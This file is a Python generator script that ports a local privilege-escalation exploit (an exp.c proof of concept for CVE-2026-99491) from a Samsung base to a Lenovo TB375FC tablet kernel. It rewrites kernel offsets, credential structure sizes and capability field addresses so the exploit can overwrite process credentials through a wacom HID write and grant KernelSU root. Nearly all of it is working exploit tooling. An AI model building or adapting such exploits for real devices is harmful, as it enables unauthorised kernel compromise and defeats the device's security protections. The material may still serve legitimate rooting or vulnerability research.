#!/usr/bin/env python3
"""Generate the Lenovo TB375FC CVE-2026-99491 exp.c from the 1Root-S26 base."""
import pathlib
import sys

base = pathlib.Path(sys.argv[1])   # S25 .../poc/99491/src/exp.c
out = pathlib.Path(sys.argv[2])    # Lenovo .../poc/99491/src/exp.c

src = base.read_text(encoding="utf-8")

HEADER = """/*
 * Lenovo TB375FC (6.1.172-android14-11-g1c369adfa332-ab16037590) CVE-2026-99491
 * wacom HID write -> KernelSU root.
 *
 * Port of the 1Root-S26 99491 PoC/EXP (MIT) to the Lenovo 6.1.172 kernel.
 *
 *  - slide: raw ftrace call_site (input_allocate_device's kmalloc 1608)
 *  - window: kcmp KCMP_VM hold (hold.c), victim frozen in exec_mmap
 *  - cred:   last kmem_cache_alloc(0xb0) by the victim at prepare_creds
 *  - write:  99491 fake input_dev; zero word (evbit 0x21, no switch
 *            event) or fixed word (evbit 0x20, switch event only, the
 *            SYN gate rejects EV_SYN so input_pass_values is never hit)
 *
 * caps: cred+0x28/+0x2a ... +0x48/+0x4a -> all cap fields = 0x0000000e00050005
 */
"""


def rep(old, new):
    global src
    if old not in src:
        sys.exit("missing pattern: " + old[:70])
    src = src.replace(old, new, 1)


rep(src[:src.index("#define _GNU_SOURCE")], HEADER)
rep('#include "s26u_runtime.h"', '#include "lenovo_runtime.h"')
rep('if (u64(p, 8) == 0xffffffc008b81204ULL + g_slide) {',
    'if (0) {\n        /* Lenovo: no kfree diagnostic site */')
rep('static const unsigned long long zoff[5] = { 0x08, 0x10, 0x18, 0x20, 0x28 };',
    'static const unsigned long long zoff[5] = { 0x04, 0x0c, 0x14, 0x1c, 0x24 };')
rep('static const unsigned long long foff[10] = {',
    'unsigned long long foff[10] = {')
rep('0x30, 0x32, 0x38, 0x3a, 0x40, 0x42, 0x48, 0x4a, 0x50, 0x52',
    'CRED_CAP_INH, CRED_CAP_INH + 2, CRED_CAP_PRM, CRED_CAP_PRM + 2,\n'
    '                CRED_CAP_EFF, CRED_CAP_EFF + 2, CRED_CAP_BSET, CRED_CAP_BSET + 2,\n'
    '                CRED_CAP_AMB, CRED_CAP_AMB + 2')
rep('/* Clear Defex PED creds_fast_hash slot for victim tgid (S26U). */',
    '/* Optional creds_fast_hash slot clear (not present on Lenovo). */')
# main-path (non-ROOTW) caps stores: Lenovo cred cap fields are at 0x28..0x48
rep('build_fixed(buf, cred + 0x3e, value);', 'build_fixed(buf, cred + 0x36, value);')
rep('build_fixed(buf, cred + 0x42, value);', 'build_fixed(buf, cred + 0x3a, value);')
rep('build_fixed(buf, cred + 0x46, value);', 'build_fixed(buf, cred + 0x3e, value);')
rep('s26u_profile_init();', 'lenovo_profile_init();')
rep('/* Derived by poc/99491/derive_s26u.py from out/s26ultra. */',
    '/* Kernel offsets come from the profile (see lenovo_runtime.h). */')
# Refuse to touch the kernel unless the profile release matches uname -r.
rep('lenovo_profile_init();\n    int r = exploit_main(argc, argv);',
    'lenovo_profile_init();\n'
    '    if (lenovo_profile_check_kernel() != 0) {\n'
    '        printf("ROOT FAIL\\n");\n'
    '        fflush(stdout);\n'
    '        return 2;\n'
    '    }\n'
    '    int r = exploit_main(argc, argv);')
# debug-only paths: report Lenovo cred size (176) instead of S25 (184)
rep('if (!strstr(line, "bytes_req=184"))', 'if (!strstr(line, "bytes_req=176"))')
rep('if (strstr(tl, "bytes_req=184") ||\n                        strstr(tl, "bytes_req=1592") ||',
    'if (strstr(tl, "bytes_req=176") ||\n                        strstr(tl, "bytes_req=1608") ||')
rep('if (u64(rd, i2 + 16) != 184ULL &&\n                            u64(rd, i2 + 16) != 216ULL)',
    'if (u64(rd, i2 + 16) != 176ULL &&\n                            u64(rd, i2 + 16) != 216ULL)')

# PARKED protection: mark fatal failures after the kcmp hold stage.
rep('int ksu_load_module_child(void);\nextern unsigned long long g_slide;',
    'int ksu_load_module_child(void);\nvoid lenovo_mark_parked(void);\nextern unsigned long long g_slide;\n\n'
    '/* Set once a kcmp hold succeeded and the victim is being used.  Any later\n'
    ' * failure is fatal for this boot and is marked via CVE_PARKED_FILE. */\n'
    'static int g_kcmp_armed;')
rep('        if (getenv("TEXTDUMP")) {\n            FILE *tf;',
    '        g_kcmp_armed = 1;\n        if (getenv("TEXTDUMP")) {\n            FILE *tf;')
rep('    if (r != 0)\n        printf("ROOT FAIL\\n");',
    '    if (r != 0) {\n        if (g_kcmp_armed)\n            lenovo_mark_parked();\n'
    '        printf("ROOT FAIL\\n");\n    }')

out.write_text(src, encoding="utf-8")
print("wrote", out, len(src), "bytes")
